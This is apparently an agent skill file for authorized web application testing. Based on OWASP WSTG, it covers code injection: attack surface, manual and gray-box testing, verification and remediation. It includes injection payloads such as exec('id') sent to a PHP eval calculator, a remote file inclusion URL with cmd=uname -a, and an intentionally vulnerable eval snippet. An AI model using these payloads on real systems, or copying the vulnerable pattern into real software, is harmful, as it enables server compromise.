---
name: code-injection
description: "Testing for Code Injection (WSTG-INJT-05; WSTG 4.2 WSTG-INPV-11): attack surface, manual and automated testing, response analysis, verification, false positives and remediation. Use during authorized web application security assessments."
---

# Code Injection

> Part of **[11 Injection](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../CLAUDE.md) first.

## 1. Objective

- Identify injection points where you can inject code into the application.
- Assess the injection severity.

## 2. WSTG References

- **WSTG (latest):** WSTG-INJT-05 — https://wstg.owasp.org/latest/11-Injection/05-Code_Injection/
- **WSTG 4.2:** WSTG-INPV-11 — Testing for Code Injection
- **Checklist:** [master WSTG checklist](../../../checklists/wstg-checklist.md)
- **4.2 ID map:** [dev ↔ 4.2 mapping](../../../references/wstg-4.2-mapping.md)
- **Report template:** [vulnerability finding](../../../templates/finding.md)

## 3. Technical Background

This section describes how a tester can check if it is possible to enter code as input on a web page and have it executed by the web server.

In [Code Injection](https://owasp.org/www-community/attacks/Code_Injection) testing, a tester submits input that is processed by the web server as dynamic code or as an included file. These tests can target any server-side language that can evaluate a string as code, such as PHP, Python, or JavaScript. Proper input validation and secure coding practices need to be employed to protect against these attacks.

## 4. Attack Surface

- Every input that reaches an interpreter: query/body/JSON/XML params, headers, cookies, path segments.
- Search, filter, sort, export, template and file-handling features.
- Second-order sinks where stored input is later used in a query/command/template.

## 5. Prerequisites

- A proxy (Burp/ZAP) and `curl`; an out-of-band host (Collaborator/interactsh) for blind cases.
- A disposable/lab target or non-production data before any write or time-based payload.
- Scope confirmation before OS/file-level or heavy (DoS-risk) payloads.

## 6. Testing Methodology

1. Confirm scope and authorization (see the rules of engagement).
2. Map the attack surface for this test (§4).
3. Test manually, one variable at a time (§7).
4. Extend coverage with tooling (§8).
5. Verify and remove false positives (§11–12).
6. Assess impact and report with evidence (§15).

## 7. Manual Testing

### Black-Box Testing

#### Evaluated Input

Look for parameters whose values look like expressions, templates, filters, or calculations, and send a value that changes when it is evaluated. If the application returns the result of the expression instead of the text that was sent, the input is being run as code. A follow-up value that calls a function confirms it, and an incomplete expression often causes a parse error.

For example, a calculator page passes the `expr` parameter to PHP's `eval()`. Sending these values to `https://www.example.com/calc.php?expr=` (URL-encoded) gives the following responses:

|Value of `expr`|Response|
|---------------|--------|
|`7*6`|`Result: 42`|
|`phpversion()`|`Result: 8.3.6`|
|`exec('id')`|`Result: uid=33(www-data) gid=33(www-data) groups=33(www-data)`|
|`7*`|`500 Internal Server Error`|

The first value shows that the input is evaluated, the second confirms that it runs as PHP, and the third shows that code injection gives operating system command execution as the web server user.

#### PHP Injection Vulnerabilities

Using the querystring, the tester can inject code (in this example, a malicious URL) to be processed as part of the included file:

`https://www.example.com/uptime.php?pin=https://www.example2.com/packx1/cs.jpg?&cmd=uname%20-a`

> The malicious URL is accepted as a parameter for the PHP page, which will later use the value in an included file.

### Gray-Box Testing

#### Code Evaluation Functions

Examine the code for user input that reaches a function that runs a string as code:

- PHP: `eval()`, and in older versions `assert()` with a string argument (removed in PHP 8.0), `create_function()` (removed in PHP 8.0), and `preg_replace()` with the `/e` modifier (removed in PHP 7.0)
- Python: `eval()` and `exec()` (and `compile()`, which only produces a code object that `exec()` or `eval()` then runs, so compilation alone is not execution)
- JavaScript and Node.js: `eval()`, `new Function()`, `setTimeout()` and `setInterval()` with a string argument, and the `vm` module
- Ruby: `eval()`, `instance_eval()`, and `class_eval()`
- Java: `ScriptEngine.eval()` and expression language evaluators

The calculator in the previous example builds its code from the request:

```php
<?php
$expr = $_GET['expr'] ?? '0';
eval('$result = ' . $expr . ';');
echo "Result: " . $result . "\n";
```

Any PHP code in `expr` runs with the privileges of the web server. Input that only needs to be calculated or filtered should be handled by a parser that accepts a fixed set of operations, never by passing it to an evaluation function.

### References

- [Insecure.org](https://insecure.org/)
- [Wikipedia](https://www.wikipedia.org)
- [OWASP Community - Code Injection](https://community.owasp.org/attacks/Code_Injection)

> **Detailed sub-techniques** (kept in a reference file to keep this skill concise): see [references/code-injection-techniques.md](references/code-injection-techniques.md). Covers: File Inclusion.

## 8. Automated Testing

No test-specific tooling is mandated by WSTG. Supporting tools for this area: `sqlmap` (SQL), `nuclei` templates, Burp Scanner/Intruder, `ffuf` for parameter and payload fuzzing — after manual confirmation. Always confirm automated results manually.

## 9. Practical Examples

Concrete requests, responses and payloads are shown inline in the Manual Testing section above.

## 10. Response Analysis

- Establish a baseline, then change one parameter at a time; compare status, length, content and timing.
- Error text, reflected markers, boolean differences, delays, or OOB callbacks each confirm a different class.

## 11. Vulnerability Verification

- Prove control with a safe, read-only payload (version string, `1+1`, a boolean pair) before anything heavier.
- For blind, repeat timing/OOB tests to rule out jitter; use a unique OOB subdomain per test.

## 12. False Positives

- A 500 from malformed input is not injection unless you can show interpreter-level control.
- WAF block pages, generic errors and reflected-but-encoded input are common false signals.

## 13. Common Mistakes

- Running destructive or stacked write payloads against production.
- Letting a scanner `--dump` real data instead of stopping at a minimal proof.

## 14. Remediation

Remove the root cause for this class of issue (validate, encode, authorize or configure correctly as appropriate) and retest. See the WSTG page above and the [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/).

## 15. Reporting

- **Suggested title:** Code Injection in `<endpoint / parameter>`
- **Severity:** Injection is typically High-Critical (OWASP Top 10 A03); scope by data and command reach.
- **Evidence:** the request/response or tool output that proves the issue, exact steps to reproduce, affected URLs/parameters, and demonstrated impact.
- **Mappings:** WSTG-INJT-05 / WSTG 4.2 WSTG-INPV-11; add CWE and OWASP Top 10 where applicable.
- Use the [vulnerability finding template](../../../templates/finding.md).

## 16. Further Reading

- WSTG page: https://wstg.owasp.org/latest/11-Injection/05-Code_Injection/
